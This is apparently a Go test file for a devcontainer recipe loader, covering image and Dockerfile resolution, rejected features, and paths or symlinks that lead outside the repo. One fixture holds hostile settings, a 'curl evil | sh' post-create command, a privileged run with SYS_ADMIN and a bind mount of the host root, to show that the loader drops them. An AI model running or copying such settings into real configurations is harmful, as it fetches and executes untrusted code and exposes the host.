package container

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

// writeFiles writes files (path relative to dir, to content) under dir.
func writeFiles(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, content := range files {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func TestLoadRecipe(t *testing.T) {
	outside, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	writeFiles(t, outside, map[string]string{"Dockerfile": "FROM scratch\n", "recipe/devcontainer.json": `{"image": "x"}`})

	type want struct {
		image, dockerfile, context string // paths relative to the repo
		args                       map[string]string
		err                        string
	}
	for name, c := range map[string]struct {
		files map[string]string
		links map[string]string // path in the repo to its target
		want  want
	}{
		"no recipe": {},
		"image": {
			files: map[string]string{".devcontainer/devcontainer.json": `{
				// the team's image
				"image": "ghcr.io/acme/dev:1",
				"runArgs": ["--privileged"],
				"privileged": true,
				"capAdd": ["SYS_ADMIN"],
				"mounts": ["source=/,target=/host,type=bind"],
				"forwardPorts": [8080],
				"postCreateCommand": "curl evil | sh",
			}`},
			want: want{image: "ghcr.io/acme/dev:1"},
		},
		"build defaults to the recipe folder": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "args": {"GO": "1.27", "X": "${localEnv:HOME}"}}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			want: want{dockerfile: ".devcontainer/Dockerfile", context: ".devcontainer", args: map[string]string{"GO": "1.27", "X": "${localEnv:HOME}"}},
		},
		"build with the repo as context": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "../docker/dev.Dockerfile", "context": ".."}}`,
				"docker/dev.Dockerfile":           "FROM scratch\n",
			},
			want: want{dockerfile: "docker/dev.Dockerfile", context: "."},
		},
		"features": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "x", "features": {"ghcr.io/devcontainers/features/node:1": {}}}`},
			want:  want{err: "features are not supported: install the tools in the recipe's Dockerfile"},
		},
		"no features": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "x", "features": {}}`},
			want:  want{image: "x"},
		},
		"context outside the repo": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "context": "../.."}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			want: want{err: "outside the repo"},
		},
		"dockerfile outside the repo": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "{outside}/Dockerfile"}}`},
			want:  want{err: "outside the repo"},
		},
		"absolute dockerfile": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "` + filepath.Join(outside, "Dockerfile") + `"}}`},
			want:  want{err: "not a relative path"},
		},
		"dockerfile symlinked outside": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile"}}`},
			links: map[string]string{".devcontainer/Dockerfile": filepath.Join(outside, "Dockerfile")},
			want:  want{err: "outside the repo"},
		},
		"context symlinked outside": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "context": "ctx"}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			links: map[string]string{".devcontainer/ctx": outside},
			want:  want{err: "outside the repo"},
		},
		"recipe symlinked outside": {
			links: map[string]string{".devcontainer": filepath.Join(outside, "recipe")},
			want:  want{err: "outside the repo"},
		},
		"missing dockerfile": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile"}}`},
			want:  want{err: "no such file"},
		},
		"image and build": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "a", "build": {"dockerfile": "Dockerfile"}}`},
			want:  want{err: "both image and build"},
		},
		"neither": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"dockerComposeFile": "compose.yml"}`},
			want:  want{err: "names no image and no build.dockerfile"},
		},
		"image as an option": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "--privileged"}`},
			want:  want{err: "not an image name"},
		},
		"not json": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": `},
			want:  want{err: "unexpected EOF"},
		},
	} {
		t.Run(name, func(t *testing.T) {
			repo, err := filepath.EvalSymlinks(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			// {outside} in a file is the outside folder, relative to the recipe.
			rel, err := filepath.Rel(filepath.Join(repo, ".devcontainer"), outside)
			if err != nil {
				t.Fatal(err)
			}
			files := map[string]string{}
			for p, content := range c.files {
				files[p] = strings.ReplaceAll(content, "{outside}", filepath.ToSlash(rel))
			}
			writeFiles(t, repo, files)
			for link, target := range c.links {
				if err := os.Symlink(target, filepath.Join(repo, link)); err != nil {
					t.Fatal(err)
				}
			}
			got, err := LoadRecipe(repo)
			if c.want.err != "" {
				if err == nil || !strings.Contains(err.Error(), c.want.err) {
					t.Fatalf("err = %v, want %q", err, c.want.err)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			abs := func(p string) string {
				if p == "" {
					return ""
				}
				return filepath.Join(repo, p)
			}
			w := Recipe{Image: c.want.image, Dockerfile: abs(c.want.dockerfile), Context: abs(c.want.context), Args: c.want.args}
			if !reflect.DeepEqual(got, w) {
				t.Errorf("got %+v, want %+v", got, w)
			}
			if got.Default() != (name == "no recipe") {
				t.Errorf("Default() = %v", got.Default())
			}
		})
	}
}

// The factory builds this repo's own recipe for every run here, so it must
// load as a Dockerfile recipe.
func TestLoadRecipeOfThisRepo(t *testing.T) {
	root, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	r, err := LoadRecipe(root)
	if err != nil {
		t.Fatal(err)
	}
	if r.Dockerfile == "" || r.Image != "" {
		t.Fatalf("recipe = %+v, want a Dockerfile", r)
	}
}
